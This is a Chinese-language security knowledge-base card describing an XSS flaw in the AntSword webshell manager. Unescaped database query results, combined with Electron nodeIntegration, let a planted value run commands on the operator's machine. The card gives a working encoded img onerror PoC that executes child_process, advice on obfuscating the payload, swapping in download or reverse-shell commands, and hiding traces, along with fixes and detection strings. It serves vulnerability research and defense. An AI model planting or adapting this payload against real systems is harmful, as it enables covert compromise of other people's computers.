---
id: web-generic-xss-antsword-db-query-result-electron-rce
title: 蚁剑数据库查询结果渲染 XSS：JSP/ASP/ASPX 自定义 shell 查询出的表数据未转义，借 Electron nodeIntegration 在操作员主机执行命令
type: scenario
domain: web
path: web/generic/xss
technique: antsword-database-result-xss-electron-rce
tags:
- xss
- electron
- nodeintegration
- antsword
- counterattack
- webshell
- database
- rce
- client-side
- red-team
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V990
  verified_at: '2026-11-21T16:39:49+08:00'
  notes: 已对照原文全文与全部9张截图核对：JSP CUSTOM 模式的 updateResult 对查询结果单元格未调用 antSword.noxss（PHP 路径对 text 调用 noxss），数据库字段中的 img onerror 在蚁剑结果表格被渲染弹窗，结合 Electron nodeIntegration 以 require child_process exec 执行 calc（图05/08/09），ASP/ASPX 经 ODBC 同样复现，均与原文一致。dedup_review 理由成立：与既有 View Site/webshell 响应渲染卡相比，本卡是数据库查询结果表格 updateResult 入口、PoC 为表数据，触发条件与代码路径不同，且已互相交叉引用，按 force 保留。原文仅给测试环境 mysql-connector-java-5.1.36 未给受影响版本，未设 affected_versions 正确。
url: /docs/web/generic/xss/web-generic-xss-antsword-db-query-result-electron-rce/
draft: false
kb_aliases:
- 蚁剑数据库 XSS
- AntSword 数据库反制
- updateResult 未过滤
- antSword.noxss 缺失
- 蜜罐数据库反杀 webshell 管理器
- AntSword custom shell XSS
---

## 一句话结论

蚁剑（AntSword）用 JSP/ASP/ASPX 等 CUSTOM 类型 shell 连接数据库后，查询结果表格的 `updateResult` 只做了字段分割、没有调用 `antSword.noxss` 转义（PHP 类型则有），被查询表里的 HTML 会被渲染；在开启 nodeIntegration 的 Electron 客户端中，攻击者预先写入数据库的 `<img onerror=...>` 即可在操作员机器上执行 `require('child_process').exec()`，实现由被控数据库反杀 webshell 管理器。

## 原理

- **数据流**：蚁剑 CUSTOM 类型的数据库功能把执行 SQL 后的响应按 `\t|\t` 和换行切分，直接作为 dhtmlxGrid 的单元格数据 `parse` 进表格；网格类型为 `txt`，但单元格内容按 HTML 渲染。CUSTOM 路径的 `updateResult` 没有 `antSword.noxss(...)`，PHP 路径的对应实现则有这层转义，这是同类数据在 PHP shell 上不弹窗、在 JSP/ASP/ASPX shell 上弹窗的原因。
- **不可信来源**：数据库内容可由目标应用、其他攻击者或防守方（蜜罐）控制，对操作员客户端而言属于不可信输入；操作员执行 `SELECT` 查看表数据即把恶意 HTML 带进客户端。
- **Electron 放大**：蚁剑基于 Electron 且渲染进程开启 nodeIntegration，渲染页内的 JS 可直接 `require('child_process').exec('calc.exe')`，XSS 直接等价于操作系统命令执行。
- **载荷约束**：文章实测在 HTML/JS 混排中直接使用单双引号容易造成语法混乱，因此最终载荷用 `String.fromCharCode(...)` 编码 JS（配合 JavaScript Obfuscator 混淆），外层属性只保留必要的双引号；命令执行后用 `this.parentNode.parentNode.removeChild(this.parentNode);` 删除自身节点，减少页面残留。
- **痕迹问题**：原始 HTML 与 HTTP 流量中都会出现载荷，容易被目标方反查；文章建议执行后删除节点，并对流量做加密处理。

## 触发条件

- 操作员使用受影响版本的蚁剑，通过 JSP/ASP/ASPX（CUSTOM 类型）shell 打开数据库管理并执行查询。
- 被查询的库/表内容可由攻击者或防守方控制（蜜罐、被入侵业务库、可写数据库账号）。
- 蚁剑渲染进程开启 nodeIntegration（旧版默认），且结果表格对单元格按 HTML 渲染。
- 操作员实际浏览到含 payload 的行（如 `SELECT *` 全表查询或首屏 LIMIT 内）。

## 利用步骤

1. 在目标数据库可控表中写入 XSS 载荷（示例存为表字段值）：
   `<img src=1 onerror="eval(String.fromCharCode(/* 编码后的 require('child_process').exec(...) */));this.parentNode.parentNode.removeChild(this.parentNode);" style="display:none;"/>`
2. 等待/诱导操作员用蚁剑连接该站点的 JSP 或 ASP/ASPX webshell，并打开数据库管理执行查询（如 `SELECT * FROM <表> ORDER BY 1 DESC LIMIT 0,20`）。
3. 结果集渲染时 `onerror` 触发，Electron 渲染进程执行 Node 代码；可用 `require('child_process').exec('calc.exe')` 验证，实战替换为下载/反弹命令。
4. 载荷执行后删除所在 DOM 节点，降低页面与截图中的可见性；对流量加密以降低被目标方溯源的风险。

## PoC

数据库字段值（概念验证）：

```html
<img src=1 onerror="eval(String.fromCharCode(114,101,113,117,105,114,101,40,39,99,104,105,108,100,95,112,114,111,99,101,115,115,39,41,46,101,120,101,99,40,39,99,97,108,99,46,101,120,101,39,41));this.parentNode.parentNode.removeChild(this.parentNode);" style="display:none;"/>
```

解码后核心：

```javascript
require('child_process').exec('calc.exe');
this.parentNode.parentNode.removeChild(this.parentNode);
```

（实战中按文章做法用 JavaScript Obfuscator 混淆并整体转成 `String.fromCharCode` 字符码，避免源码/流量中出现明显命令字符串。）

## 变体与关联

- 关联：[[web-generic-xss-antsword-webshell-response-electron-rce]]——同一客户端、同一根因（不可信远端数据 + nodeIntegration），但该卡入口是 View Site/webshell 响应渲染，本卡入口是数据库查询结果表格（CUSTOM shell 的 `updateResult` 未 noxss），触发链路与 PoC 不同。
- 关联：[[web-generic-xss-electron-nodeintegration-renderer-rce]]（Electron 渲染进程 XSS → require 的通用原理）。
- 变体：PHP 类型 shell 的数据库结果因有 `antSword.noxss` 不触发；ASP/ASPX 走 ODBC 连接同样未过滤；不同蚁剑版本/网格组件的渲染行为可能不同。

## 检测与防御

- 工具侧：数据库结果渲染前统一调用 `antSword.noxss`；关闭 nodeIntegration、启用 contextIsolation/sandbox，用 contextBridge 暴露最小 API；升级到修复版本。
- 操作员侧：在隔离虚拟机运行蚁剑并限制出网；不要对来源不明的数据库/表执行全表查询后直接查看结果；避免在客户端保留明文凭据。
- 检测：查询结果中出现 `<img`、`onerror`、`String.fromCharCode`、`child_process`、`require(` 等特征；蚁剑主机出现异常子进程（calc、powershell、bash -c 等）。
